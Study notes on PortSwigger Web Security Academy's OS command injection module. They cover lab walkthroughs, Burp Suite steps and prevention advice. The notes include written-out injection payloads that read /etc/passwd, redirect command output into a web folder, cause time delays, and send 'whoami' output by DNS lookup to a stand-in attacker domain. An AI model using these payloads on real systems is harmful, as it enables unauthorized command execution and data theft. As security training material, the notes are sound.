# OS Command Injection — PortSwigger Web Security Academy

[🇮🇩 Bahasa Indonesia](os-command-injection-id.md)

﷽

## What is OS command injection?

![OS command injection](images/overview/command-injection.png)

OS command injection is also known as shell injection. It allows an attacker to execute operating system (OS) commands on the server that is running an application, and typically fully compromise the application and its data. Often, an attacker can leverage an OS command injection vulnerability to compromise other parts of the hosting infrastructure, and exploit trust relationships to pivot the attack to other systems within the organization.

## Injecting OS commands

In this example, a shopping application lets the user view whether an item is in stock in a particular store. This information is accessed via a URL:

```
https://insecure-website.com/stockStatus?productID=381&storeID=29
```
To provide the stock information, the application must query various legacy systems. For historical reasons, the functionality is implemented by calling out to a shell command with the product and store IDs as arguments:

```
stockreport.pl 381 29
```
This command outputs the stock status for the specified item, which is returned to the user. The application implements no defenses against OS command injection, so an attacker can submit the following input to execute an arbitrary command:

```
& echo aiwefwlguh &
```
If this input is submitted in the `productID` parameter, the command executed by the application is:

```
stockreport.pl & echo aiwefwlguh & 29
```
The `echo` command causes the supplied string to be echoed in the output. This is a useful way to test for some types of OS command injection. The `&` character is a shell command separator. In this example, it causes three separate commands to execute, one after another.

The output returned to the user is:

```
Error - productID was not provided
aiwefwlguh
29: command not found
```
The three lines of output demonstrate that:

- The original `stockreport.pl` command was executed without its expected arguments, and so returned an error message.
- The injected `echo` command was executed, and the supplied string was echoed in the output.
- The original argument `29` was executed as a command, which caused an error.

Placing the additional command separator `&` after the injected command is useful because it separates the injected command from whatever follows the injection point. This reduces the chance that what follows will prevent the injected command from executing.

### Lab: OS command injection, simple case

This lab contains an OS command injection vulnerability in the product stock checker. The application executes a shell command containing user-supplied product and store IDs, and returns the raw output from the command in its response.

To solve the lab, execute the `whoami` command and retrieve the output.

<details>
<summary>Lab details, screenshots & walkthrough 0.1</summary>

**Screenshots:**

![Product page — stock check](images/lab-0.1-os-command-injection-simple-case/01-product-page-stock-check.png)

![Burp Suite — normal stock check request/response](images/lab-0.1-os-command-injection-simple-case/02-burp-stock-request-response.png)

![Burp Suite — test pipe character syntax error](images/lab-0.1-os-command-injection-simple-case/03-test-pipe-character-syntax-error.png)

![Burp Suite — command injection reading /etc/passwd](images/lab-0.1-os-command-injection-simple-case/04-command-injection-etc-passwd.png)

![Lab solved — whoami returns academy](images/lab-0.1-os-command-injection-simple-case/05-lab-solved.png)

![Product page overview](images/lab-0.1-os-command-injection-simple-case/06-product-page-overview.png)

##### Tutorial

1. Navigate to product page, click "Check stock"
2. Intercept in Burp: `POST /product/stock` with `productId=2&storeId=1`
3. Test injection: `storeId=1|` → syntax error confirms shell execution
4. Inject `storeId=1|cat /etc/passwd` → returns user list
5. For solution: `storeId=1|whoami` → returns `academy`
6. Submit `academy` to complete lab

##### Reference

<details>
<summary>1. Command Injection - Lab #1 OS command injection, simple case — Rana Khalil </summary>

Video: https://www.youtube.com/watch?v=GDUadTiXXVk
Purpose: In this video, we cover Lab #1 in the Command Injection module of the Web Security Academy. This lab contains an OS command injection vulnerability in the product stock checker. The application executes a shell command containing user-supplied product and store IDs, and returns the raw output from the command in its response. To solve the lab, we execute the whoami command to determine the name of the current user.

</details>

<details>
<summary>2. OS Command Injection - Simple Case by z3nsh3ll</summary>

Video: https://www.youtube.com/watch?v=fyloiMlGNFI
Purpose: In this video we answer the question 'What is OS Command injection'. We also see a demonstration of the concept with a simple example where a web server is vulnerable to this type of exploit.
</details>

<details>
<summary>3. OS Command Injection, simple case — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=clUDnn66BR8
Purpose: This video shows the lab solution of "OS command injection, simple case" from Web Security Academy (Portswigger)

</details>

</details>

## Useful commands

After you identify OS command injection vulnerability, it's useful to execute some initial commands to obtain information about the system. Below is a summary of some commands that are useful on Linux and Windows platforms:

| Purpose of command | Linux | Windows |
|---|---|---|
| Name of current user | `whoami` | `whoami` |
| Operating system | `uname -a` | `ver` |
| Network configuration | `ifconfig` | `ipconfig /all` |
| Network connections | `netstat -an` | `netstat -an` |
| Running processes | `ps -ef` | `tasklist` |

## Blind OS command injection vulnerabilities

Many instances of OS command injection are blind vulnerabilities. This means that the application does not return the output from the command within its HTTP response. Blind vulnerabilities can still be exploited, but different techniques are required.

As an example, imagine a website that lets users submit feedback about the site. The user enters their email address and feedback message. The server-side application then generates an email to a site administrator containing the feedback. To do this, it calls out to the `mail` program with the submitted details:

```
mail -s "This site is great" -aFrom:peter@normal-user.net feedback@vulnerable-website.com
```
The output from the `mail` command (if any) is not returned in the application's responses, so using the `echo` payload won't work. In this situation, you can use a variety of other techniques to detect and exploit a vulnerability.

### Detecting blind OS command injection using time delays

You can use an injected command to trigger a time delay, enabling you to confirm that the command was executed based on the time that the application takes to respond. The `ping` command is a good way to do this, because lets you specify the number of ICMP packets to send. This enables you to control the time taken for the command to run:

```
& ping -c 10 127.0.0.1 &
```
This command causes the application to ping its loopback network adapter for 10 seconds.

### Lab: Blind OS command injection with time delays

This lab contains a blind OS command injection vulnerability in the feedback function.

The application executes a shell command containing the user-supplied details. The output from the command is not returned in the response.

<details>
<summary>Lab details, screenshots & walkthrough 0.2</summary>

To solve the lab, exploit the blind OS command injection vulnerability to cause a 10 second delay.

**Screenshots:**

![Feedback page](images/lab-0.2-blind-time-delays/01-feedback-page.png)

![Burp Suite — normal feedback submit](images/lab-0.2-blind-time-delays/02-burp-normal-feedback-submit.png)

![Burp Suite — test injection with sleep 10](images/lab-0.2-blind-time-delays/03-test-injection-sleep-10.png)

![Burp Suite — test injection with spaced sleep 10](images/lab-0.2-blind-time-delays/04-test-injection-sleep-10-spaced.png)

![Burp Suite — response showing 10 sec delay](images/lab-0.2-blind-time-delays/05-response-10-sec-delay.png)

![Lab solved](images/lab-0.2-blind-time-delays/06-lab-solved.png)

##### Tutorial

1. Open feedback page, fill form, submit normally
2. Intercept in Burp: `POST /feedback/submit` with `email=iMoon07@portswigger.com`
3. Test injection: `email=iMoon07@portswigger.com||sleep 10||` — response takes ~10 seconds
4. Confirm with spaced payload: `email=iMoon07@portswigger.com|| sleep 10 ||` — same 10s delay
5. Burp shows "Done 114 bytes | 10.195 millis" confirming blind RCE via time delay
6. Lab solved

##### Reference

<details>
<summary>4. Command Injection - Lab #2 Blind OS command injection with time delays — Rana Khalil </summary>

Video: https://www.youtube.com/watch?v=YHQXfPWo1vI
Purpose: In this video, we cover Lab #2 in the Command Injection module of the Web Security Academy. This lab contains a blind OS command injection vulnerability in the feedback function. The application executes a shell command containing the user-supplied details. The output from the command is not returned in the response. To solve the lab, we exploit the blind OS command injection vulnerability to cause a 10 second delay.

</details>

<details>
<summary>5. Blind OS Command Injection, with time delays — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=clUDnn66BR8
Purpose: This video shows the lab solution of "Blind OS command injection with time delays" from Web Security Academy (Portswigger)

</details>

</details>

### Exploiting blind OS command injection by redirecting output

You can redirect the ouput from the injected command into a file within the web root that you can then retrieve using the browser. For example, if the application serves static resources from the filesystem localtion `/var/www/static`, then you can submit the following input:

```
& whoami > /var/www/static/whoami.txt &
```
The `>` character sends the output from the `whoami` command to the specified file. You can then use the browser to fetch `https://vulnerable-website.com/whoami.txt` to retrieve the file, and view the output from the injected command.

### Lab: Blind OS command injection with output redirection

This lab contains a blind OS command injection vulnerability in the feedback function.

The application executes a shell command containing the user-supplied details. The output from the command is not returned in the response. However, you can use output redirection to capture the output from the command. There is a writable folder at:

```
/var/www/images/
```

<details>
<summary>Lab details, screenshots & walkthrough 0.3</summary>

The application serves the images for the product catalog from this location. You can redirect the output from the injected command to a file in this folder, and then use the image loading URL to retrieve the contents of the file.

To solve the lab, execute the `whoami` command and retrieve the output.

**Screenshots:**

![Feedback page](images/lab-0.3-blind-output-redirection/01-feedback-page.png)

![Burp Suite — normal feedback submit](images/lab-0.3-blind-output-redirection/02-burp-normal-feedback-submit.png)

![Burp Suite — test injection with sleep 10](images/lab-0.3-blind-output-redirection/03-test-injection-sleep-10.png)

![Burp Suite — test injection sleep 10 v2](images/lab-0.3-blind-output-redirection/04-test-injection-sleep-10-v2.png)

![Burp Suite — response 10 sec delay](images/lab-0.3-blind-output-redirection/05-response-10-sec-delay.png)

![Burp Suite — GET existing image 21.jpg to find path](images/lab-0.3-blind-output-redirection/06-injection-whoami-redirect.png)

![Burp Suite — inject whoami redirect to imoon07.txt](images/lab-0.3-blind-output-redirection/07-get-redirected-output-whoami.png)

![Browser — GET imoon07.txt returns whoami output](images/lab-0.3-blind-output-redirection/08-injection-cat-etc-passwd-redirect.png)

![Burp Suite — inject cat /etc/passwd redirect to imoon07.txt](images/lab-0.3-blind-output-redirection/09-get-redirected-etc-passwd.png)

![Browser — GET imoon07.txt returns full passwd](images/lab-0.3-blind-output-redirection/10-lab-solved.png)

![Burp Suite — whoami request detail](images/lab-0.3-blind-output-redirection/11-burp-whoami-request.png)

![Burp Suite — cat /etc/passwd request detail](images/lab-0.3-blind-output-redirection/12-burp-cat-etc-passwd-request.png)

![Lab solved confirmation](images/lab-0.3-blind-output-redirection/13-lab-solved-confirmation.png)

##### Tutorial

1. Open feedback page, submit normally — intercept in Burp: `POST /feedback/submit`
2. Confirm blind RCE with time delay: `email=test@test.com||sleep 10||` — 10.232s delay
3. Find writable path: use Repeater to GET `/image?filename=21.jpg` — confirms `/var/www/images/` accessible via image endpoint
4. Inject whoami output redirection: `email=test@portswigger.com||whoami>/var/www/images/imoon07.txt||`
5. Retrieve output: `GET /image?filename=imoon07.txt` → returns `peter-rSjPiz`
6. Inject cat /etc/passwd redirection: `email=test@portswigger.com||cat /etc/passwd>/var/www/images/imoon07.txt||`
7. Retrieve: `GET /image?filename=imoon07.txt` → full `/etc/passwd` output
8. Submit `peter-rSjPiz` as answer to complete lab

##### Reference

<details>
<summary>6. Command Injection - Lab #3 Blind OS command injection with output redirection — Rana Khalil </summary>

Video: https://www.youtube.com/watch?v=4Wl9Ap8cmqQ
Purpose: In this video, we cover Lab #3 in the Command Injection module of the Web Security Academy. This lab contains a blind OS command injection vulnerability in the feedback function. The application executes a shell command containing the user-supplied details. The output from the command is not returned in the response. However, you can use output redirection to capture the output from the command. There is a writable folder at: /var/www/images/.

</details>

<details>
<summary>7. Blind OS Command Injection, with output redirection — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=Cocf02tBZak
Purpose: This video shows the lab solution of "Blind OS command injection with output redirection" from Web Security Academy (Portswigger)

</details>

</details>

### Exploiting blind OS command injection using out-of-band (OAST) techniques

You can use an injected command that will trigger an out-of-band network interaction with a system that you control, using OAST techniques. For example:

```
& nslookup kgji2ohoyw.web-attacker.com &
```
This payload uses the `nslookup` command to cause a DNS lookup for the specified domain. Then attacker can monitor to see if the lookup happens, to confirm if the command was successfully injected.

### Lab: Blind OS command injection with out-of-band interaction

<details>
<summary>Lab details, screenshots & walkthrough 0.4</summary>


This lab contains a blind OS command injection vulnerability in the feedback function.

The application executes a shell command containing the user-supplied details. The command is executed asynchronously and has no effect on the application's response. It is not possible to redirect output into a location that you can access. However, you can trigger out-of-band interactions with an external domain.

To solve the lab, exploit the blind OS command injection vulnerability to issue a DNS lookup to Burp Collaborator.

> Note: To prevent the Academy platform being used to attack third parties, our firewall blocks interactions between the labs and arbitrary external systems. To solve the lab, you must use Burp Collaborator's default public server.

##### Tutorial

1. This lab requires **Burp Collaborator** (Burp Suite Professional).
2. **Not completed** — skipped because it needs Burp Collaborator's default public server.

##### Reference

<details>
<summary>4. Command Injection - Lab #4 Blind OS command injection with out-of-band interaction — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=GUT03VBj7Vc
Purpose: This lab contains a blind OS command injection vulnerability in the feedback function. To solve the lab, exploit the vulnerability to issue a DNS lookup to Burp Collaborator.
</details>

<details>
<summary>Blind OS command injection with out-of-band interaction — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=ocqIy3zsZgo
Purpose: Video solution of "Blind OS command injection with out-of-band interaction".
</details>

</details>

### Exploiting blind OS command injection using out-of-band (OAST) techniques - Continued 

The out-of-band channel provides an easy way to exfiltrate the output from injected commands:

```
& nslookup `whoami`.kgji2ohoyw.web-attacker.com &
```
This causes a DNS lookup to the attacker's domain containing the result of the `whoami` command:

```
wwwuser.kgji2ohoyw.web-attacker.com
```

### Lab: Blind OS command injection with out-of-band data exfiltration

<details>
<summary>Lab details, screenshots & walkthrough 0.5</summary>


This lab contains a blind OS command injection vulnerability in the feedback function.

The application executes a shell command containing the user-supplied details. The command is executed asynchronously and has no effect on the application's response. It is not possible to redirect output into a location that you can access. However, you can trigger out-of-band interactions with an external domain.

To solve the lab, execute the `whoami` command and exfiltrate the output via a DNS query to Burp Collaborator. You will need to enter the name of the current user to complete the lab.

> Note: To prevent the Academy platform being used to attack third parties, our firewall blocks interactions between the labs and arbitrary external systems. To solve the lab, you must use Burp Collaborator's default public server.

##### Tutorial

1. This lab requires **Burp Collaborator** (Burp Suite Professional).
2. **Not completed** — skipped because it needs Burp Collaborator's default public server.

##### Reference

<details>
<summary>5. Command Injection - Lab #5 Blind OS command injection with out-of-band data exfiltration — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=oAYwt19DlGw
Purpose: This lab contains a blind OS command injection vulnerability. To solve the lab, execute `whoami` and exfiltrate the output via a DNS query to Burp Collaborator.
</details>

<details>
<summary>Blind OS command injection with out-of-band data exfiltration — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=SliqOK3RgEA
Purpose: Video solution of "Blind OS command injection with out-of-band data exfiltration".
</details>

</details>

## Ways of injecting OS commands

You can use a number of shell metacharacters to perform OS command injection attacks. A number of characters function as command separators, allowing commands to be chained together. The following command separators work on both Windows and Unix-based systems:

- `&`
- `&&`
- `|`
- `||`

The following command separators work only on Unix-based systems:

- `;`
- Newline (`0x0a` or `\n`)

On Unix-based systems, you can also use backticks or the dollar character to perform inline execution of an injected command within the original command:

- `` injected command ``
- `$(injected command)

The different shell metacharacters have subtly different behaviours that might change whether they work in certain situations. This could impact whether they allow in-band retrieval of command output or are useful only for blind exploitation.

Sometimes, the input that you control appears within quotation marks in the original command. In this situation, you need to terminate the quoted context (using `"` or `'`) before using suitable shell metacharacters to inject a new command.

## How to prevent OS command injection attacks

The most effective way to prevent OS command injection vulnerabilities is to never call out to OS commands from application-layer code. In almost all cases, there are different ways to implement the required functionality using safer platform APIs.

If you have to call out to OS commands with user-supplied input, then you must perform strong input validation. Some examples of effective validation include:

- Validating against a whitelist of permitted values.
- Validating that the input is a number.
- Validating that the input contains only alphanumeric characters, no other syntax or whitespace.

Never attempt to sanitize input by escaping shell metacharacters. In practice, this is just to error-prone and vulnerable to being bypassed by a skilled attacker.

## Well done! You've completed OS Command Injection.

**OS Command Injection**

This learning path covers OS command injection — from injecting shell metacharacters and useful commands to blind detection via time delays, output redirection, and out-of-band (OAST) techniques — plus how to prevent them.

[PortSwigger – OS Command Injection Learning Path](https://portswigger.net/web-security/os-command-injection)

**Status:** Completed ✓